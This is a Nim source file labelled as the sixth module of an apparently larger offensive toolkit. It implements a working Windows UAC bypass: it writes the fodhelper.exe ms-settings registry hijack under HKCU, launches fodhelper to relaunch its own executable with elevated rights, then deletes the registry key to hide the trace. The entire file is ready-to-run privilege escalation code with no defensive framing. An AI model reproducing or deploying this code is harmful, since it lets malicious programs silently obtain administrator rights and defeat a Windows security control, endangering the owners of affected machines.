# ============================================================================
# MODULE 6 : UAC BYPASS
# ============================================================================

import os, osproc, winim/lean

proc isAdmin(): bool =
  try:
    let testFile = r"C:\Windows\System32\test_admin.tmp"
    writeFile(testFile, "test")
    removeFile(testFile)
    return true
  except:
    return false

proc bypassUACFodhelper(payload: string): bool =
  echo "[*] UAC Bypass via fodhelper.exe"
  
  try:
    let regKey = r"HKCU\Software\Classes\ms-settings\Shell\Open\command"
    discard execShellCmd("reg add \"" & regKey & "\" /f")
    discard execShellCmd("reg add \"" & regKey & "\" /ve /d \"" & payload & "\" /f")
    discard execShellCmd("reg add \"" & regKey & "\" /v DelegateExecute /f")
    echo "[+] Registry keys created"
    
    echo "[*] Launching fodhelper.exe..."
    discard execShellCmd("start fodhelper.exe")
    
    sleep(2000)
    discard execShellCmd("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f")
    
    echo "[+] UAC bypass executed"
    return true
  except Exception as e:
    echo "[-] Error: ", e.msg
    return false

when isMainModule:
  echo "\n=== UAC Bypass Module ===\n"
  
  if isAdmin():
    echo "[+] Already admin"
  else:
    echo "[*] Running as standard user"
    let currentExe = getAppFilename()
    let payload = "\"" & currentExe & "\""
    
    if bypassUACFodhelper(payload):
      echo "\n[+] Bypass successful!"
    else:
      echo "\n[-] Bypass failed"
